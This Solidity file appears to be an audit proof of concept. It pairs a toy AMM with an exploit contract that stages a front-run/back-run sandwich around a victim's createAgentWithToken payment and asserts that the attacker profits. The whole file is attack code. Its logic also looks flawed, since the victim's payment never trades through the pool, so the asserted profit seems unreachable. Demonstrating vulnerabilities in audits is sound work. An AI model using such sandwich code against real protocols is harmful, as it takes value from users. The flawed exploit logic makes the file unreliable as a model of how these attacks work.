// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract SimpleAMM_9116_L06_r3 {
    MockERC20 public tokenA;
    MockERC20 public tokenB;
    uint256 public reserveA;
    uint256 public reserveB;

    constructor(MockERC20 _a, MockERC20 _b) {
        tokenA = _a;
        tokenB = _b;
    }

    function addLiquidity(uint256 a, uint256 b) external {
        tokenA.transferFrom(msg.sender, address(this), a);
        tokenB.transferFrom(msg.sender, address(this), b);
        reserveA += a;
        reserveB += b;
    }

    function swapAforB(uint256 aIn) external returns (uint256 bOut) {
        tokenA.transferFrom(msg.sender, address(this), aIn);
        uint256 aInWithFee = aIn * 997;
        bOut = (aInWithFee * reserveB) / (reserveA * 1000 + aInWithFee);
        reserveA += aIn;
        reserveB -= bOut;
        tokenB.transfer(msg.sender, bOut);
    }

    function swapBforA(uint256 bIn) external returns (uint256 aOut) {
        tokenB.transferFrom(msg.sender, address(this), bIn);
        uint256 bInWithFee = bIn * 997;
        aOut = (bInWithFee * reserveA) / (reserveB * 1000 + bInWithFee);
        reserveB += bIn;
        reserveA -= aOut;
        tokenA.transfer(msg.sender, aOut);
    }
}

contract Exploit_9116_L06_r3 is ExhibitHarness {
    address constant FEE = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        // Protocol setup: whitelist payment token and set creation cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE);

        // Deploy a liquid AMM pool for the volatile payment token
        MockERC20 quote = new MockERC20();
        SimpleAMM_9116_L06_r3 pool = new SimpleAMM_9116_L06_r3(mockToken, quote);
        mockToken.mint(address(this), 10000e18);
        quote.mint(address(this), 10000e18);
        mockToken.approve(address(pool), type(uint256).max);
        quote.approve(address(pool), type(uint256).max);
        pool.addLiquidity(10000e18, 10000e18);

        // Victim funds and approves the protocol for normal agent creation
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _measureToken(address(quote));

        // Attacker front-run: buy mockToken on the pool, pushing price up
        quote.mint(ATTACKER, 1000e18);
        vm.startPrank(ATTACKER);
        quote.approve(address(pool), type(uint256).max);
        mockToken.approve(address(pool), type(uint256).max);
        pool.swapBforA(1000e18);
        vm.stopPrank();

        // Victim executes createAgentWithToken (payment leg hits payWithERC20)
        bytes32 pid = keccak256("proj");
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        // Attacker back-run: sell mockToken back into the pool at inflated price
        vm.startPrank(ATTACKER);
        uint256 bal = mockToken.balanceOf(ATTACKER);
        pool.swapAforB(bal);
        vm.stopPrank();

        // Assert the attacker extracted value from the sandwich (quote profit)
        uint256 attackerQuote = quote.balanceOf(ATTACKER);
        assertGt(attackerQuote, 1000e18, "no sandwich profit extracted");
    }
}
